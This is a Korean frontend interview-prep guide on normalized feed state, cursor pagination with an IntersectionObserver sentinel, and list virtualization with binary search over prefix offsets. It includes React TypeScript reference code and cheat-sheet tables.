무한 스크롤에서 사용자가 목록 맨 아래에 도달했는지 알아내려고 과거처럼 `window.addEventListener('scroll', ...)` 안에서 매 프레임 `getBoundingClientRect()`를 호출하면, 구획 1(`0.0`)에서 배운 **강제 동기 레이아웃(Layout Thrashing)**이 매 스크롤마다 터져 메인 스레드가 버벅거립니다. 대신 브라우저 네이티브 API인 **`IntersectionObserver`**를 생성해 목록 맨 아래의 보이지 않는 1px짜리 표식 요소(**센티넬, Sentinel DOM**)를 관찰 등록해 두면, 메인 스레드 블로킹 없이 해당 요소가 화면 뷰포트(또는 지정한 여백 `rootMargin`)에 들어오는 순간에만 비동기로 콜백을 깨워줍니다.

**내부 동작과 불변식**
1. **클라이언트 상태 정규화 (`byId` 해시맵 + `allIds` 순서 배열):**
   서버가 내려준 중첩 배열 `[{ id: 'p1', author: { id: 'u1', name: 'Kim' }, liked: false }, { id: 'p2', author: { id: 'u1', name: 'Kim' }, liked: false }]`를 그대로 배열 상태에 넣으면 동일 작성자 `u1`의 정보나 공유 게시글 객체가 여러 곳에 복제됩니다. 이 상태에서 사용자가 프로필 이름을 바꾸거나 한 카드에서 좋아요를 **낙관적 업데이트(Optimistic Update)**해도 다른 카드에 복제된 사본은 갱신되지 않아 화면 정합성이 깨지고, 특정 게시글 하나를 찾으려면 매번 배열을 `O(n)` 순회해야 합니다.
   해결책은 관계형 데이터베이스처럼 클라이언트 메모리를 평탄화하는 **정규화(Normalization)**입니다.
   * **`postsById: Record<string, Post>` / `usersById: Record<string, User>`:** ID를 키로 하는 단일 진실 공급원(Single Source of Truth) 테이블로 `O(1)` 조회와 `O(1)` 부분 갱신을 보장합니다. (Part 4에서 배운 `React.memo`와 결합하면 `p1`의 좋아요만 토글했을 때 `postsById['p1']` 객체 참조만 새로 만들어지므로 나머지 999개 게시글 컴포넌트는 100% Bailout됩니다!)
   * **`feedIds: readonly string[]`:** 화면에 노출할 정렬 순서와 중복 삽입 여부만 관리하는 가벼운 ID 배열입니다.

2. **Offset Pagination의 결함과 Cursor Pagination 불변식:**
   실시간 피드에서 오프셋 방식(`GET /feed?offset=20&limit=20`, 즉 2 페이지 요청)을 쓰면 심각한 정합성 버그가 터집니다. 사용자가 1페이지(글 1~20번)를 읽는 30초 동안 다른 사용자들이 **새 글 3개를 상단에 작성**하면 기존 글들이 전부 3칸씩 뒤로 밀립니다. 직후 사용자가 스크롤을 내려 `offset=20`을 요청하면 **방금 1페이지 하단에서 이미 봤던 18, 19, 20번 글이 2페이지 상단에 또 중복 노출**되며, 반대로 윗글이 삭제되면 아직 안 본 글이 영구 누락됩니다.
   반면 **Cursor Pagination(`GET /feed?cursor=post_1892&limit=20`)**은 마지막으로 읽은 항목의 고유 식별자(또는 타임스탬프+ID 복합 커서)를 기준점으로 넘겨 "이 커서보다 이전 글 20개를 달라"고 요청합니다. 상단에 새 글이 몇 개가 추가·삭제되든 기준 커서 아래쪽 데이터 위치는 흔들리지 않으므로 중복·누락이 차단되고 서버 DB 역시 인덱스(`WHERE id < :cursor`)를 바로 타서 뒤쪽 페이지에서도 `O(log N)` 속도를 유지합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
Cursor Pagination의 유일한 트레이드오프는 게시판 하단의 `[1] [2] ... [45]`처럼 **임의의 `N`번째 페이지로 즉시 점프할 수 없다**는 점입니다(관리자 백오피스 표에서는 여전히 Offset 방식이 쓰이는 이유). 또한 무한 스크롤 구현 시 `IntersectionObserver` 콜백 안에서 현재 이미 로딩 중(`isFetchingMore`)이거나 더 이상 다음 페이지가 없는 경우(`nextCursor === null`)를 가드하지 않으면 바닥에서 무한 중복 요청이 발사됩니다.

```tsx
import { useCallback, useEffect, useRef, useState } from 'react';

export interface FeedItemDto {
  readonly id: string;
  readonly authorId: string;
  readonly authorName: string;
  readonly body: string;
  readonly liked: boolean;
}

export interface NormalizedFeedStore {
  readonly postsById: Readonly<Record<string, { id: string; authorId: string; body: string; liked: boolean }>>;
  readonly usersById: Readonly<Record<string, { id: string; name: string }>>;
  readonly feedIds: readonly string[];
  readonly nextCursor: string | null;
  readonly hasMore: boolean;
}

const INITIAL_FEED_STORE: NormalizedFeedStore = {
  postsById: {},
  usersById: {},
  feedIds: [],
  nextCursor: null,
  hasMore: true,
};

// 1. 순수 정규화 병합 리듀서: 중복 ID 유입을 방어하고 엔티티를 단일 테이블로 평탄화
export function mergeFeedPage(
  prev: NormalizedFeedStore,
  incomingItems: readonly FeedItemDto[],
  nextCursor: string | null,
): NormalizedFeedStore {
  const nextPosts = { ...prev.postsById };
  const nextUsers = { ...prev.usersById };
  const seenIds = new Set(prev.feedIds);
  const nextIds = [...prev.feedIds];

  for (const dto of incomingItems) {
    if (!seenIds.has(dto.id)) {
      seenIds.add(dto.id);
      nextIds.push(dto.id);
    }
    nextPosts[dto.id] = {
      id: dto.id,
      authorId: dto.authorId,
      body: dto.body,
      liked: dto.liked,
    };
    nextUsers[dto.authorId] = {
      id: dto.authorId,
      name: dto.authorName,
    };
  }

  return {
    postsById: nextPosts,
    usersById: nextUsers,
    feedIds: nextIds,
    nextCursor,
    hasMore: nextCursor !== null,
  };
}

// 2. O(1) 단일 엔티티 낙관적 좋아요 토글 (다른 게시글 객체 참조는 100% 그대로 보존!)
export function toggleLikeNormalized(
  state: NormalizedFeedStore,
  postId: string,
): NormalizedFeedStore {
  const target = state.postsById[postId];
  if (!target) return state;

  return {
    ...state,
    postsById: {
      ...state.postsById,
      [postId]: { ...target, liked: !target.liked },
    },
  };
}

// 3. IntersectionObserver 센티넬 기반 Cursor 무한 스크롤 컴포넌트
export function InfiniteNormalizedFeed({
  fetchPage,
}: {
  readonly fetchPage: (cursor: string | null) => Promise<{
    readonly items: readonly FeedItemDto[];
    readonly nextCursor: string | null;
  }>;
}) {
  const [store, setStore] = useState<NormalizedFeedStore>(INITIAL_FEED_STORE);
  const [isLoading, setIsLoading] = useState(false);
  const sentinelRef = useRef<HTMLDivElement | null>(null);
  const loadingLockRef = useRef(false); // 비동기 중복 호출 즉시 차단용 동기 락

  const loadNextChunk = useCallback(async (cursor: string | null) => {
    if (loadingLockRef.current) return;
    loadingLockRef.current = true;
    setIsLoading(true);
    try {
      const res = await fetchPage(cursor);
      setStore((prev) => mergeFeedPage(prev, res.items, res.nextCursor));
    } finally {
      loadingLockRef.current = false;
      setIsLoading(false);
    }
  }, [fetchPage]);

  useEffect(() => {
    const sentinelEl = sentinelRef.current;
    if (!sentinelEl || !store.hasMore) return;

    // 뷰포트 하단 200px 전에 미리 다음 커서 페이지를 프리페치하여 끊김 없는 스크롤 구현
    const observer = new IntersectionObserver(
      (entries) => {
        if (entries[0]?.isIntersecting && !loadingLockRef.current) {
          void loadNextChunk(store.nextCursor);
        }
      },
      { rootMargin: '0px 0px 200px 0px' },
    );

    observer.observe(sentinelEl);
    return () => observer.disconnect();
  }, [store.hasMore, store.nextCursor, loadNextChunk]);

  return (
    <section>
      <ul>
        {store.feedIds.map((id) => {
          const post = store.postsById[id];
          const author = store.usersById[post.authorId];
          return (
            <li key={id}>
              <strong>{author?.name}</strong>: {post.body}
              <button
                type="button"
                onClick={() => setStore((prev) => toggleLikeNormalized(prev, id))}
              >
                {post.liked ? '좋아요 취소' : '좋아요'}
              </button>
            </li>
          );
        })}
      </ul>

      {/* 바닥 감지용 센티넬 요소 */}
      {store.hasMore && <div ref={sentinelRef} style={{ height: 1 }} aria-hidden="true" />}
      {isLoading && <p aria-live="polite">피드 더 불러오는 중...</p>}
    </section>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 클라이언트 상태를 `byId` 맵과 `allIds` 배열로 정규화하면 중복 데이터 불일치와 `O(n)` 탐색을 제거해 `O(1)` 낙관적 업데이트가 가능해지며, `IntersectionObserver`와 결합한 Cursor Pagination은 실시간 피드에서 Offset 방식의 항목 중복·누락 결함을 원천 방지합니다.
> * **[선택 기준 / 트레이드오프]** 임의 페이지 번호 점프와 전체 건수 표시가 필수인 정적 관리자 테이블은 Offset Pagination을, 실시간 삽입이 빈번한 무한 스크롤 타임라인·채팅은 Cursor Pagination을 선택합니다.
> * **[실무·코딩 체크리스트]** `IntersectionObserver`에 `rootMargin: '0px 0px 200px 0px'` 여유를 주면 사용자가 실제 바닥에 닿기 직전에 다음 청크를 미리 받아와 로딩 스피너 대기 시간을 감출 수 있습니다.

---

<a id="list-virtualization-and-binary-search"></a>
### `10.0` 대용량 리스트 Virtualization(가상 스크롤) 원리와 가변 높이 이진 탐색

**인과 도입**
직전 `9.7`의 무한 스크롤 피드를 사용자가 30분 동안 계속 내려 `feedIds`에 항목이 **50,000개** 쌓였거나, 금융·로그 대시보드에 10만 행을 띄워야 하는 마지막 관문을 생각해 봅시다. 상태를 아무리 완벽하게 정규화했더라도 실제 브라우저 화면에 `<li>` DOM 노드를 5만 개 마운트해 두면, 구획 1(`0.0`)에서 배운 브라우저의 Style·Layout·Paint 계산 대상 노드가 5만 개로 불어나 메모리가 수백 MB씩 치솟고 스크롤과 클릭이 얼어붙습니다. 이 물리적 한계를 깨고 10만 개 리스트에서도 실제 DOM 노드 개수를 **항상 20~30개 상수 `O(1)`로 고정**하는 최종 무기가 **Virtualization(가상 스크롤 / Windowing)**입니다.

**선행 기저: 스크롤 기하학(`scrollTop` · `clientHeight`)과 `ResizeObserver`**
프론트엔드 미경험자를 위해 가상 스크롤 수식에 쓰이는 브라우저 컨테이너 좌표계를 정의합니다.
* **`viewportHeight`(`clientHeight`):** 스크롤 가능한 바깥 창문(컨테이너 `<div>`)의 눈에 보이는 세로 높이(예: `600px`)입니다.
* **`scrollTop`:** 사용자가 맨 위(`0px`)에서부터 아래로 얼마나 스크롤해 내려왔는지를 나타내는 픽셀 거리입니다.
* **`ResizeObserver`:** 특정 DOM 요소의 실제 렌더링된 가로·세로 크기가 텍스트 줄바꿈이나 이미지 로드로 인해 변할 때마다 레이아웃 스래싱 없이 변경된 크기를 비동기로 알려주는 브라우저 표준 관찰자 API입니다.

**내부 동작과 불변식**
가상 스크롤의 핵심 착시는 **"전체 데이터 길이만큼의 빈 높이 막대(Spacer)를 세워 브라우저 기본 스크롤바 비율은 진짜처럼 유지하되, 실제 DOM에는 현재 창문(`scrollTop ~ scrollTop + viewportHeight`)에 걸치는 아이템 조각만 잘라 마운트하고 GPU 합성 속성인 `transform: translateY(offsetY)`로 제 위치에 밀어 넣는 것"**입니다.

아이템 높이가 일정한지 여부에 따라 인덱스 탐색 알고리즘이 두 단계로 나뉩니다.

1. **고정 높이 리스트 (`O(1)` 산술 계산과 `overscan`):**
   모든 행의 높이가 `itemHeight`(예: `48px`)로 같다면 전체 스페이서 높이는 `totalCount * itemHeight`이고, 현재 화면 첫 번째로 보여야 할 시작 인덱스는 나눗셈 한 번(`rawStart = Math.floor(scrollTop / itemHeight)`)으로 **`O(1)`**에 즉시 구해집니다.
   이때 가시 영역에 딱 맞는 개수만 그리면 사용자가 마우스 휠을 빠르게 휙 굴렸을 때 React 리렌더링이 스크롤 속도를 미처 따라잡지 못해 위아래에 하얀 빈 공간(**White Flash**)이 비칩니다. 이를 막기 위해 화면 위아래 보이지 않는 바깥쪽에 여분으로 미리 마운트해 두는 완충 행 개수가 **`overscan`**(보통 위아래 `3 ~ 5`개)입니다.

2. **가변 높이 리스트 (추정 높이 + `ResizeObserver` 실측 + 누적합 이진 탐색 `O(log N)`):**
   SNS 게시글처럼 본문 길이에 따라 행마다 높이가 제각각일 때는 단순 나눗셈이 불가능합니다.
   * **1단계 (초기 추정):** 아직 화면에 그려본 적 없는 행들은 평균 추정치(`estimatedHeight`, 예: `80px`)를 부여해 각 행의 시작 Y좌표를 담은 **누적 오프셋 배열(Prefix Sum, `offsets[i]`)**을 구성합니다.
   * **2단계 (이진 탐색):** 누적 오프셋 배열은 항상 오름차순 정렬 상태이므로, 현재 `scrollTop`이 걸치는 시작 인덱스를 **이진 탐색(Binary Search)으로 `O(log N)`**(10만 개여도 최대 17번 비교)에 찾아냅니다.
   * **3단계 (실측 보정):** 해당 행이 뷰포트에 들어와 실제 DOM에 마운트되면 **`ResizeObserver`**로 실제 높이를 측정해 추정치와의 오차를 누적 오프셋 배열에 갱신 반영합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
시스템 설계 면접에서는 가상 스크롤을 무조건 만능 해법으로 외치는 대신 그 **구조적 트레이드오프**를 먼저 짚어내야 높은 평가를 받습니다.
* **브라우저 내장 검색(`Ctrl+F`) 및 접근성 한계:** 화면 밖의 99,970개 항목은 실제 DOM에 아예 존재하지 않으므로 사용자가 브라우저 기본 `Ctrl+F`로 텍스트를 찾거나 스크린 리더로 전체 목록 개수를 훑는 기능이 동작하지 않습니다. 따라서 도메인 요구사항상 문서 내 검색이 중요하다면 자체 인앱 검색창 API를 함께 제공하거나(`aria-rowcount` / `aria-rowindex` 명시 포함), 전통적인 페이지네이션을 대안으로 제시해야 합니다.
* **`overscan` 과다 설정 역효과:** 빈 화면을 피하겠다고 `overscan`을 100개씩 주면 스크롤할 때마다 수백 개의 무거운 컴포넌트가 Diffing되어 다시 프레임 드랍이 발생하므로 `3 ~ 6` 수준으로 유지해야 합니다.

아래 코드는 라이브 코딩 면접에서 바로 출제되는 **고정 높이 `O(1)` 가상 스크롤 컴포넌트**와 **가변 높이 누적 오프셋 이진 탐색기(`O(log N)`)**의 완결된 표준 구현입니다.

```tsx
import { useState, type ReactNode, type UIEvent } from 'react';

export interface VirtualRange {
  readonly startIndex: number;
  readonly endIndex: number;
  readonly offsetY: number;
  readonly totalHeight: number;
}

// 1. 고정 높이 O(1) 가시 범위 계산기 (라이브 코딩 핵심 순수 함수)
export function computeFixedVirtualRange(
  scrollTop: number,
  viewportHeight: number,
  itemHeight: number,
  totalCount: number,
  overscan = 4,
): VirtualRange {
  if (totalCount <= 0 || itemHeight <= 0) {
    return { startIndex: 0, endIndex: -1, offsetY: 0, totalHeight: 0 };
  }

  const rawStart = Math.floor(scrollTop / itemHeight);
  const visibleCount = Math.ceil(viewportHeight / itemHeight);

  const startIndex = Math.max(0, rawStart - overscan);
  const endIndex = Math.min(totalCount - 1, rawStart + visibleCount + overscan);

  return {
    startIndex,
    endIndex,
    offsetY: startIndex * itemHeight,
    totalHeight: totalCount * itemHeight,
  };
}

// 2. 가변 높이 리스트용 누적 오프셋(Prefix Sum) 이진 탐색기 — O(log N) 시작 인덱스 추출
//    offsets 배열 정의: offsets[i]는 i번째 아이템의 시작 Y 좌표, offsets[totalCount]는 전체 높이
export function findStartIndexBinarySearch(
  offsets: readonly number[],
  scrollTop: number,
): number {
  const itemCount = offsets.length - 1;
  if (itemCount <= 0) return 0;

  let low = 0;
  let high = itemCount - 1;

  while (low <= high) {
    const mid = (low + high) >>> 1;
    const itemTop = offsets[mid];
    const itemBottom = offsets[mid + 1];

    if (scrollTop < itemTop) {
      high = mid - 1;
    } else if (scrollTop >= itemBottom) {
      low = mid + 1;
    } else {
      return mid; // itemTop <= scrollTop < itemBottom 구간 정확히 일치!
    }
  }
  return Math.min(itemCount - 1, Math.max(0, low));
}

// 3. 10만 건 데이터를 O(1) DOM 개수로 렌더링하는 실전 VirtualList 컴포넌트
export interface VirtualListProps<T> {
  readonly items: readonly T[];
  readonly viewportHeight: number;
  readonly itemHeight: number;
  readonly overscan?: number;
  readonly getKey: (item: T, index: number) => string;
  readonly renderRow: (item: T, index: number) => ReactNode;
}

export function VirtualList<T>({
  items,
  viewportHeight,
  itemHeight,
  overscan = 4,
  getKey,
  renderRow,
}: VirtualListProps<T>) {
  const [scrollTop, setScrollTop] = useState(0);

  function handleScroll(e: UIEvent<HTMLDivElement>) {
    setScrollTop(e.currentTarget.scrollTop);
  }

  const { startIndex, endIndex, offsetY, totalHeight } = computeFixedVirtualRange(
    scrollTop,
    viewportHeight,
    itemHeight,
    items.length,
    overscan,
  );

  const visibleSlice = endIndex >= startIndex ? items.slice(startIndex, endIndex + 1) : [];

  return (
    <div
      role="list"
      aria-rowcount={items.length}
      onScroll={handleScroll}
      style={{
        height: viewportHeight,
        overflowY: 'auto',
        position: 'relative',
      }}
    >
      {/* 전체 스크롤바 비율을 실제 데이터 길이와 동일하게 유지하는 빈 높이 스페이서 */}
      <div style={{ height: totalHeight, position: 'relative' }}>
        {/* Part 1(0.1) 불변식: Layout 재계산 없이 GPU 합성만 수행하는 translateY로 가시 창 이동 */}
        <div
          style={{
            position: 'absolute',
            top: 0,
            left: 0,
            right: 0,
            transform: `translateY(${offsetY}px)`,
            willChange: 'transform',
          }}
        >
          {visibleSlice.map((item, localIdx) => {
            const actualIndex = startIndex + localIdx;
            return (
              <div
                key={getKey(item, actualIndex)}
                role="listitem"
                aria-rowindex={actualIndex + 1}
                style={{ height: itemHeight, boxSizing: 'border-box' }}
              >
                {renderRow(item, actualIndex)}
              </div>
            );
          })}
        </div>
      </div>
    </div>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 가상 스크롤은 전체 높이를 빈 스페이서로 유지한 채 현재 뷰포트 구간과 위아래 `overscan` 여유분만 실제 DOM에 마운트하고 `transform: translateY`로 배치해 DOM 노드 수를 상수 `O(1)`로 고정하며, 가변 높이 아이템은 추정 높이와 `ResizeObserver` 실측치를 누적 오프셋 배열에서 이진 탐색(`O(log N)`)해 처리합니다.
> * **[선택 기준 / 트레이드오프]** 수천 행 이상의 피드·그리드에서 렌더링 메모리와 FPS를 극적으로 살려주지만 브라우저 기본 `Ctrl+F` 페이지 내 검색과 SEO·스크린 리더 전체 탐색이 제한되므로, 항목이 수백 개 이하라면 일반 렌더링(또는 CSS `content-visibility: auto`)을 우선 검토합니다.
> * **[실무·코딩 체크리스트]** 가상 스크롤 내부 행의 `key`에 슬라이스 내부 상대 인덱스(`0 ~ 15`)를 쓰면 스크롤할 때마다 Part 2(`2.2`)의 상태 오바인딩이 발생하므로 반드시 원본 데이터의 도메인 고유 ID(`getKey(item)`)를 부여해야 합니다.

### 구획 11 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **클라이언트 상태 정규화 (`byId` / `allIds`)** | 중첩 DTO 배열을 `postsById`·`usersById` 맵과 `feedIds` 순서 배열로 평탄화해 엔티티별 단일 진실 공급원(SSOT)과 `O(1)` 갱신 보장 | 중첩 배열을 그대로 저장하면 동일 작성자·게시글 사본 간 낙관적 업데이트 불일치가 생기고, 단건 수정 시 배열 복제로 하위 카드 전체 리렌더링 유발 | `mergeFeedPage`에서 `Set`으로 중복 ID를 걸러 병합하고, 좋아요 토글 시 대상 `postId` 객체 참조만 교체해 나머지 `React.memo` 카드의 Bailout 유지 |
| **`IntersectionObserver` + Cursor Pagination** | 하단 `1px` 센티넬에 `IntersectionObserver`(`rootMargin: '0px 0px 200px 0px'`)를 붙여 프리페치하고 `nextCursor` 기준으로 다음 페이지 조회 | `scroll` 이벤트에서 `getBoundingClientRect()`를 호출하면 Layout Thrashing이 터지고, Offset 방식은 실시간 상단 글 추가·삭제 시 항목 중복·누락 유발 | 동기 락(`loadingLockRef`)과 `hasMore`(`nextCursor !== null`) 가드로 바닥 중복 호출을 막고, 실시간 피드는 Cursor(정적 관리자 표는 Offset) 선택 |
| **고정 높이 `O(1)` 가상 스크롤** | `totalCount * itemHeight` 스페이서로 스크롤바 비율을 유지하고 `Math.floor(scrollTop / itemHeight)`와 위아래 `overscan`(3~5개)만 `translateY`로 배치 | 수만 개 DOM을 그대로 마운트하면 Style·Layout 비용이 폭증하고, `overscan` 부재 시 White Flash, `key`에 상대 인덱스 사용 시 상태 오바인딩 발생 | 실제 DOM 개수를 상수 `O(1)`로 고정하고 `key`는 원본 도메인 ID(`getKey(item, actualIndex)`)를 사용하며 `overscan`은 `3~6` 수준 유지 |
| **가변 높이 이진 탐색 & 트레이드오프** | 미측정 행은 `estimatedHeight`로 누적 오프셋 배열(`offsets`)을 만들어 `scrollTop`을 이진 탐색(`O(log N)`)하고 `ResizeObserver` 실측값으로 보정 | 화면 밖 항목이 실제 DOM에 없어 브라우저 기본 `Ctrl+F` 검색과 스크린 리더 전체 탐색이 동작하지 않아 도메인 검색 요구사항과 충돌 가능 | 수백 행 이하는 일반 렌더링이나 `content-visibility: auto`를 우선 검토하고, 가상 스크롤 시 자체 인앱 검색 API와 `aria-rowcount`·`aria-rowindex` 병기 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. 실시간 피드 무한 스크롤에서 Offset Pagination(`?offset=20`) 대신 Cursor Pagination을 써야 하는 결정적 이유는 무엇인가요?**
>   **A.** 1페이지를 읽는 동안 상단에 새 글이 추가되거나 삭제되면 Offset 기준 위치가 밀려 이미 본 글이 중복 노출되거나 미확인 글이 누락되지만, 마지막 항목 기준의 Cursor Pagination은 상단 변동과 무관하게 중복·누락 없이 인덱스(`O(log N)`) 성능을 유지합니다.
> * **Q. 대용량 리스트에 가상 스크롤(Virtualization)을 적용할 때 반드시 인지하고 보완해야 하는 한계는 무엇인가요?**
>   **A.** 뷰포트 밖의 항목은 실제 DOM에 마운트되지 않으므로 브라우저 기본 `Ctrl+F` 페이지 내 검색과 스크린 리더의 전체 목록 탐색이 작동하지 않아, 자체 인앱 검색 API와 `aria-rowcount`·`aria-rowindex` 속성을 함께 설계해야 합니다.
> * **Q. 행 높이가 제각각인 가변 높이 리스트에서는 가상 스크롤 시작 인덱스를 어떻게 `O(log N)`으로 찾고 보정하나요?**
>   **A.** 아직 렌더링하지 않은 행은 평균 추정 높이를 부여해 오름차순 누적 오프셋 배열(`offsets`)을 구성한 뒤 `scrollTop`이 속한 인덱스를 이진 탐색(`O(log N)`)으로 찾고, 실제 DOM에 마운트된 행은 `ResizeObserver`로 실측해 누적 오프셋 오차를 갱신합니다.

---

## 부록 A. `0 → 10` 선형 인과 체인 총정리

이로써 프론트엔드 경험이 없는 TypeScript 개발자의 출발점(`0`)에서 시작해 시니어급 React · Next.js 시스템 설계(`10`)까지 단 하나의 전방 참조나 지엽적 사족 없이 24개 핵심 카드가 하나의 필연적인 인과 사슬로 연결되었습니다.

* **축 `0 ~ 1` (브라우저와 선언적 UI 기저):** 가변 DOM 트리의 Layout/Paint 비용과 16.6ms 프레임 예산, `Microtask`/`MessageChannel`, 클로저·`Object.is` 불변식 위에서 왜 명령형 DOM과 동기 재귀 Stack Reconciler가 한계에 부딪혔는지 증명했습니다.
* **축 `2 ~ 4` (클라이언트 코어 엔진과 최적화):** 힙 연결 리스트 **Fiber**와 Double Buffering, `O(n)` `key` Diffing, 순수 Render / 동기 Commit 분리, 31비트 `Lane` 스케줄링 위에서 Hooks 단방향 연결 리스트 규칙, Stale Closure 해법, 페인트 전후 Effect 분기, 루트 이벤트 위임, 자동 배칭, Fiber Bailout 4조건(`Context` 관통 및 `useSyncExternalStore` 스냅샷 안정성)을 도출했습니다.
* **축 `5 ~ 7` (비동기 경계와 풀스택 서버 아키텍처):** `Suspense`(`StableSuspense` 게이트)와 `ErrorBoundary` 경계를 서버로 확장해 Streaming SSR과 Selective Hydration(영속 캐시 복원 해시 가드)을 연결하고, 번들 크기 `0`인 **RSC Flight 직렬화(`children` 슬롯 합성)**, `React.cache` vs `cacheTag` 무효화, Server Action 재인증·PRG(`303`), 그리고 Soft 404 및 JSON-LD Stored XSS 방어까지 봉합했습니다.
* **축 `8 ~ 10` (제품 시스템 설계와 대규모 UI 엔지니어링):** 모든 코어 불변식을 **RADIO 5단계** 위에 올려 명령형·선언형 캐시 시간 통합(`seq` + `populatedAt`), 레이스 컨디션 없는 Autocomplete, 정규화된 Cursor 무한 스크롤 피드, 그리고 `O(1)` DOM 가상 스크롤로 완성했습니다.
